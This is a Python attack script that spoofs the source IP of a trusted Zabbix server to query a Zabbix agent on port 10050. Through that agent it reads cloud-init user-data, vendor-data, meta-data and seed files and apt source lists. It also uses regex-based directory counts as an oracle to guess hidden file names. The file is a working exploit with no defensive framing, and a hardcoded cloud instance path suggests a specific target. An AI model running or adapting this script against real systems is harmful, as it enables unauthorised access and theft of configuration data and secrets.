#!/usr/bin/env python3
import json
import os
import time

from zabbix_spoof import RawTCPClient, get_iface_ipv4, zabbix_query

IFACE = os.environ.get("IFACE", "eth0")
SRC_IP = os.environ.get("ZBX_SRC_IP", "92.53.116.111")
PORT = int(os.environ.get("ZBX_TARGET_PORT", "10050"))
BODY_CAP = 8000
INST = "/var/lib/cloud/instances/408ae64c-97fe-4246-b538-e499f4f697c9"


def qb(client, target_ip, key, timeout=2.0):
    r = zabbix_query(client, SRC_IP, target_ip, PORT, key, retries=1, response_timeout=timeout)
    body = (r.get("response") or {}).get("body")
    if isinstance(body, str) and len(body) > BODY_CAP:
        r["response"]["body"] = body[:BODY_CAP] + f"...<truncated total={len(body)}>"
    return (r.get("response") or {}).get("body"), r


def emit(tag, **kw):
    print(tag, json.dumps(kw, ensure_ascii=False))


def main():
    print("=== ZBX_FINAL2_BEGIN ===")
    print("UTC", time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()))
    own_ip = os.environ.get("OWN_IP") or get_iface_ipv4(IFACE)
    target_ip = os.environ.get("ZBX_TARGET_IP", own_ip)
    print("OWN_IP", own_ip, "TARGET", target_ip, "SRC", SRC_IP)
    client = RawTCPClient(IFACE, own_ip)
    try:
        # 1. Read discovered cloud-init custom config.
        for p in (
            "/etc/cloud/cloud.cfg.d/99-custom.cfg",
            "/etc/cloud/cloud.cfg.d/90_dpkg.cfg",
            "/etc/cloud/cloud.cfg.d/05_logging.cfg",
        ):
            b, _ = qb(client, target_ip, f"vfs.file.contents[{p}]")
            emit("CFG", path=p, body=b)

        # 2. Cloud-init instance artifacts.
        inst_files = [
            f"{INST}/datasource",
            f"{INST}/meta-data.txt",
            f"{INST}/meta-data.json",
            f"{INST}/boot-finished",
            f"{INST}/vendor-data.txt",
            f"{INST}/user-data.txt",
            f"{INST}/cloud-config.txt",
        ]
        for p in inst_files:
            b, _ = qb(client, target_ip, f"vfs.file.contents[{p}]")
            emit("INST_FILE", path=p, body=b)

        for sub in ("scripts", "handlers", "sem"):
            d = f"{INST}/{sub}"
            b, _ = qb(client, target_ip, f"vfs.dir.count[{d},^.*$]")
            emit("INST_DIR_COUNT", path=d, count=b)
            if isinstance(b, str) and b.strip().isdigit() and int(b.strip()) > 0:
                # discover cloud-init part names
                for i in range(1, 11):
                    for nm in (f"part-{i:03d}", f"part-{i:03d}.sh", f"part-handler-{i:03d}"):
                        fb, _ = qb(client, target_ip, f"vfs.file.contents[{d}/{nm}]")
                        if isinstance(fb, str) and "No such file" not in fb:
                            emit("INST_PART", path=f"{d}/{nm}", body=fb)

        # 3. Seed directories.
        for d in ("/var/lib/cloud/seed", "/var/lib/cloud/seed/config_drive", "/var/lib/cloud/seed/nocloud", "/var/lib/cloud/seed/nocloud-net"):
            b, _ = qb(client, target_ip, f"vfs.dir.count[{d}]")
            emit("SEED_DIR", path=d, count=b)
        for p in (
            "/var/lib/cloud/seed/config_drive/user-data",
            "/var/lib/cloud/seed/config_drive/meta-data",
            "/var/lib/cloud/seed/config_drive/vendor-data",
            "/var/lib/cloud/seed/config_drive/network-config",
            "/var/lib/cloud/seed/nocloud/user-data",
            "/var/lib/cloud/seed/nocloud/meta-data",
            "/var/lib/cloud/seed/nocloud/vendor-data",
            "/var/lib/cloud/seed/nocloud-net/user-data",
            "/var/lib/cloud/seed/nocloud-net/meta-data",
        ):
            b, _ = qb(client, target_ip, f"vfs.file.contents[{p}]")
            emit("SEED_FILE", path=p, body=b)

        # 4. Discover and read the zabbix apt source file.
        oracles = [
            r".*zabbix.*",
            r"^zabbix.*list$",
            r"^zabbix.*save$",
            r"^zabbix.*distUpgrade$",
            r"^zabbix.*sources$",
            r"^zabbix.*repo.*$",
            r"^zabbix-.*$",
            r"^zabbix_.*$",
            r"^zabbix[0-9].*$",
            r".*\.list$",
            r".*\.sources$",
            r".*\.save$",
        ]
        for rx in oracles:
            b, _ = qb(client, target_ip, f"vfs.dir.count[/etc/apt/sources.list.d,{rx}]")
            emit("APT_ORACLE", regex=rx, count=b)
        for nm in (
            "zabbix.list.save", "zabbix.list.distUpgrade", "zabbix.list.bak", "zabbix.list.old",
            "zabbix.list.dpkg-dist", "zabbix.list.dpkg-old", "zabbix.sources.save",
            "zabbix-6.0.list", "zabbix_6.0.list", "zabbix6.list", "zabbix6.0.list",
            "zabbix-agent.list", "zabbix-agent.sources", "zabbix-official.list",
            "zabbix-repo.list", "zabbix_repo.list", "repo.zabbix.com.list", "zabbix.com.list",
            "zabbix.list.dpkg-new", "zabbix.sources.distUpgrade", "zabbix.sources.save",
        ):
            b, _ = qb(client, target_ip, f"vfs.file.contents[/etc/apt/sources.list.d/{nm}]")
            if isinstance(b, str) and "No such file" not in b:
                emit("APT_FILE", name=nm, body=b)

        # 5. Remaining cloud.cfg.d name categories.
        for rx in (r".*custom.*", r".*logging.*", r".*dpkg.*", r".*ubuntu.*", r".*cloud.*", r".*init.*", r".*meta.*", r".*vendor.*", r".*user.*"):
            b, _ = qb(client, target_ip, f"vfs.dir.count[/etc/cloud/cloud.cfg.d,{rx}]")
            emit("CFGD_ORACLE", regex=rx, count=b)
    finally:
        client.close()
    print("=== ZBX_FINAL2_DONE ===")


if __name__ == "__main__":
    main()
